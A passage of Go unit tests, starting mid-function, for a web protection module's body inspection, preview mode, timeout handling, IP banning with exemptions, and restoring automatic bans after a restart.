		if body, _ := p.ReadBody(post("POST", contentType, attack), nil); string(body) != attack {
			t.Errorf("%s: body was not read", name)
		}
	}

	//Off unless asked for, and never enforced in preview
	p, _, _ = newTestProtector(t, nil)
	if body, _ := p.ReadBody(post("POST", "", attack), nil); body != nil {
		t.Error("body read while the setting is off")
	}
	p, _, _ = newTestProtector(t, func(s *Settings) { s.InspectBodies, s.Preview = true, true })
	if p.CheckBody(r, "198.51.100.1", []byte(attack)) != "" || len(p.Bans()) != 1 {
		t.Error("preview: the attack must be listed, not rejected")
	}

	//A client that does not send its body in time
	p, _, _ = newTestProtector(t, inspect)
	slow := post("POST", "text/plain", attack)
	slow.Body = io.NopCloser(failingReader{os.ErrDeadlineExceeded})
	if _, timedOut := p.ReadBody(slow, func(time.Time) error { return nil }); !timedOut {
		t.Error("timeout not reported")
	}
}

func TestBanAttacker(t *testing.T) {
	for name, test := range map[string]struct {
		change       func(*Settings)
		client       string
		want, listed bool
	}{
		"enforced": {nil, "198.51.100.1", true, true},
		"preview":  {func(s *Settings) { s.Preview = true }, "198.51.100.1", false, true},
		"off":      {func(s *Settings) { s.Enabled = false }, "198.51.100.1", false, false},
		"private":  {nil, "192.168.1.5", false, false},
		"exempt":   {func(s *Settings) { s.ExemptIPs = []string{"198.51.100.0/24"} }, "198.51.100.1", false, false},
	} {
		p, _, _ := newTestProtector(t, test.change)
		for range 2 {
			got := p.BanAttacker("test", Detection{ClientIP: test.client, Request: request("/", browser)})
			if got != test.want || len(p.Bans()) == 1 != test.listed {
				t.Errorf("%s: banned %v, bans %v", name, got, p.Bans())
			}
		}
		if p.TakeBansChanged() != test.listed || p.TakeBansChanged() {
			t.Errorf("%s: change not reported once", name)
		}
	}
}

func TestRestoreAutomaticBans(t *testing.T) {
	p, now, _ := newTestProtector(t, nil)
	p.BanAttacker("test", Detection{ClientIP: "198.51.100.1", Request: request("/", browser)})
	saved := p.Bans()

	restarted, later, _ := newTestProtector(t, nil)
	*later = *now
	restarted.RestoreBans(saved)
	if !restarted.ShouldBlock(request("/", browser), "198.51.100.1") {
		t.Error("ban lost")
	}
	*later = later.Add(61 * time.Minute)
	if restarted.ShouldBlock(request("/", browser), "198.51.100.1") {
		t.Error("ban did not end")
	}

	off, _, _ := newTestProtector(t, func(s *Settings) { s.Enabled = false })
	off.RestoreBans(saved)
	if len(off.Bans()) != 0 {
		t.Error("automatic ban restored although the protection is off")
	}
}
